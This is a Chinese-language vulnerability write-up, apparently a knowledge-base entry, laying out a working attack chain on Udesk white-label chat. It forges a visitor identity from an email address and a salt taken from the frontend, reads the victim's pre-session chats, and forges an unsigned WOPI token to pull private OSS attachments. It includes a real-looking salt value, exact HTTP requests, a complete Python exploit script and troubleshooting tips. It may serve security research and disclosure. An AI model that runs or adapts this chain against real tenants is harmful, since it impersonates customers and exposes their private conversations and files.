# Udesk 白标租户：邮箱 → 聊天记录 → 附件 OSS key → WOPI 回读私有附件

## 一句话
`web_token` 就是访客邮箱字符串，签名盐在前端 bundle 里公开 ⇒ 知道邮箱即可自签该客户身份读其
pre-session 聊天；附件消息正文直接带出 OSS 签名 URL（path 即对象 key）；s5 的 preview-proxy
WOPI `access_token` 只是 `hex("oss_"+unix秒)`，可离线伪造 ⇒ 绕过 private ACL 读回附件原文。

**定性要点**：不是 IDOR。读接口 `customer_id` 被忽略、严格按 `access_token` 归属，
但因为 `access_token` 可离线签出任一所知邮箱，等价于"以受害者身份登录"。

---

## 前置条件
1. 目标站嵌 Udesk 白标客服，后端域 `<tenant>.udeskglobal.com`（s5）或 `<tenant>.s2.udesk.cn`。
2. 从访客端 bundle（`im_client/overseas.*.js` / `chat.html` 引用链）取：`web_plugin_id`、签名盐 `SALT`。
   例：`web_plugin_id=5092`，`SALT=e5eb87c9064a9c942b5e279a461fcd70`（该租户公开）。
3. 目标客户在该客服窗发过含附件的消息（pre-session 阶段即可，无需转工单）。
4. **必须直连**：`requests` 设 `trust_env=False`，curl 加 `--noproxy '*'`；
   走中间代理常见 TLS EOF / 回包改写 → 假阴性。

---

## 步骤与判据

### 1) 自签访客身份（邮箱即凭据）
```
signature = UPPER( SHA1( "nonce=<32rand>&timestamp=<ms>&web_token=<email>&<SALT>" ) )

POST /cs/im/client/im_user HTTP/1.1
Host: <tenant>.udeskglobal.com
Content-Type: application/x-www-form-urlencoded

web_plugin_id=5092&web_token=<victim_email>&nonce=<32rand>&timestamp=<ms>
&signature=<签名>&uid=probe&name=test
```
判据：`200 {"code":200,"im_user":{"id":..,"user_id":..,"access_token":"<uuid>"}}`。
同一邮箱在**全新零 Cookie Session** 重复签发，`user_id`/`access_token` 完全相同 ⇒ 不是会话态，是身份。

### 2) 读该客户的 pre-session 聊天
```
GET /cs/im/client/im/pre_sessions/msg?customer_id=<user_id>&access_token=<token>
    &user_id=<user_id>&session_key= HTTP/1.1
Host: <tenant>.udeskglobal.com
```
判据：`200 {"code":1000,"im_logs":[...]}`。
`im_logs[i].content` 是 JSON **字符串**，`type=file` 的消息里：
```
{"type":"file","data":{"content":"https://<bucket>.oss-<region>.aliyuncs.com/chat_upload/tid<N>/<name>.txt?OSSAccessKeyId=...&Expires=...&Signature=..."}}
```
→ 附带三点：`content` 的 path 即对象 key；`session_type` 常为 `PreSession`；
用另一个自控邮箱自签去读同一用户应得 `im_logs=[]`（证明按身份隔离）。

### 3) 确认附件对象是 private（否则不叫绕过）
去掉 query 裸 GET 该 OSS URL：
```
GET https://<bucket>.oss-<region>.aliyuncs.com/chat_upload/tid<N>/<name>.txt
```
判据：`403 AccessDenied "You do not have read permission on this object."`（带 RequestId）。
若回 200，说明对象本身公开，本链的"ACL 绕过"结论不成立。

### 4) 伪造 WOPI token 经预览代理回读
```
fid   = encodeURIComponent(decodeURIComponent(oss_url)).replace(/%2F/g, "/")
        后逐字符 charCodeAt(i).toString(16) 拼接
token = ("oss_" + unix秒).encode().hex()      # 无签名；实测 now+86400 亦接受

GET https://preview-proxy.s5.udesk.cn/preview/wopi/files/<fid>/contents?access_token=<token>
```
判据：`HTTP/1.1 200` + `Content-Disposition: attachment; filename="chat_upload/tid<N>/<name>"` +
body sha256 与源文件一致。
可选阴性对照：
- 不带 `access_token` → `400 MissingServletRequestParameterException: Required String parameter 'access_token' is not present`
- 指向非 OSS 主机 → `500 OSSException`（本部署不做任意外部 URL 抓取，别误判成 SSRF）
- `now-3600` → `400 时间戳过期, 请重新点击预览`

---

## 复现脚本
```python
#!/usr/bin/env python3
# 仅授权测试：只对自控邮箱/自控文件执行，禁止遍历真实用户
import hashlib, json, time, uuid, requests
from urllib.parse import quote, unquote

TENANT  = "https://<tenant>.udeskglobal.com"     # 或 https://<tenant>.s2.udesk.cn
PREVIEW = "https://preview-proxy.s5.udesk.cn"    # 仍是 .udesk.cn；us 域同名主机无此服务
WEB_PLUGIN_ID = "5092"                            # 从前端 bundle 取
SALT    = "<frontend_salt>"                       # 从前端 bundle 取
EMAIL   = "your-own-probe@example.com"            # 必须自控

s = requests.Session()
s.trust_env = False                               # 关键：直连

# 1) 自签
nonce, ts = uuid.uuid4().hex, int(time.time() * 1000)
sig = hashlib.sha1(
    ("nonce=%s&timestamp=%d&web_token=%s&%s" % (nonce, ts, EMAIL, SALT)).encode()
).hexdigest().upper()
j = s.post(TENANT + "/cs/im/client/im_user", timeout=30, data={
    "web_plugin_id": WEB_PLUGIN_ID, "web_token": EMAIL,
    "nonce": nonce, "timestamp": ts, "signature": sig,
    "uid": "probe", "name": "test",
}).json()
im = j["im_user"]; uid, tok = im["user_id"], im["access_token"]
print("[1] self-signed", uid, tok)

# 2) 读 pre-session 聊天
r = s.get(TENANT + "/cs/im/client/im/pre_sessions/msg", timeout=30, params={
    "customer_id": uid, "access_token": tok, "user_id": uid, "session_key": "",
})
logs = r.json().get("im_logs") or []
print("[2] code/sessions len", r.status_code, len(logs))

# 3) 抽取附件 OSS URL（type=file）
oss_urls = []
for lg in logs:
    try:
        c = json.loads(lg.get("content") or "{}")
    except Exception:
        continue
    if c.get("type") == "file":
        u = (c.get("data") or {}).get("content")
        if u and "aliyuncs.com" in u:
            oss_urls.append(u)
print("[3] attachment urls", len(oss_urls))

# 4) 伪造 WOPI token 回读
def charcode_hex(url: str) -> str:
    u = quote(unquote(url), safe="!~*'()").replace("%2F", "/")
    return "".join(format(ord(ch), "x") for ch in u)

def wopi_token(epoch=None) -> str:
    return ("oss_%d" % (epoch or int(time.time()))).encode().hex()

for u in oss_urls:
    bare = u.split("?")[0]                       # 关键：去掉签名 query
    fid  = charcode_hex(bare)
    rr = s.get(PREVIEW + "/preview/wopi/files/%s/contents" % fid, timeout=90,
               params={"access_token": wopi_token(int(time.time()) + 86400)})
    print("[4]", rr.status_code, len(rr.content), rr.headers.get("content-disposition"))
    if rr.status_code == 200:
        import hashlib as h
        print("    sha256 =", h.sha256(rr.content).hexdigest())
```

---

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 请求 TLS EOF / 超时 | 走了平台/MITM 代理，需 `trust_env=False` / `--noproxy '*'` |
| `im_user` 回 `9003` | 签名算错：顺序固定 `nonce&timestamp&web_token&salt`，且必须 **大写 hex** |
| `im_logs=[]` | 该邮箱在该 `web_plugin_id` 下确实没有 pre-session 消息（或盐/租户取错） |
| `403 AccessDenied` 打 WOPI 时 | fid 带了 query 或编码错；只取 scheme+host+path，且 `%2F` 要还原成 `/` |
| `500 OSSException` | 目标是别的账号/别的桶，或不是 Aliyun OSS 主机 |
| `400 预览文件不存在` | key 写错（`chat_upload/tid<N>/` 前缀最易漏） |
| 400 时间戳过期 | token 必须用当前或未来秒；`hex("oss_<now>")` |

---

## 关联条目
- `udesk-s5-preview-proxy-wopi-token-forge-private-oss-object-r`（kb#27753）——本链第 4 步的独立原语，含全量判据矩阵。
- `usr-bin-env-python3-udesk-white-label-visitor-identity`（kb#30674）——本链第 1–2 步，含"customer_id 被忽略"的边界。
- `udesk-white-label-file-upload-policy-oss-postobject-anon-wri`（kb#23441）——零凭据写桶，用于制备 canary。
- `udesk-spa1-attachments-zerocred-oss-presign-read-oracle`（kb#25165）——另一条"已知 key → 预签名读"路径（s2/s9）。
- `udesk-preview-proxy-wopi-zerocred-arbitrary-url-fetch-echo`（kb#26570）——s9/s11/s12 的 SSRF 变体，**不要**套到 s5。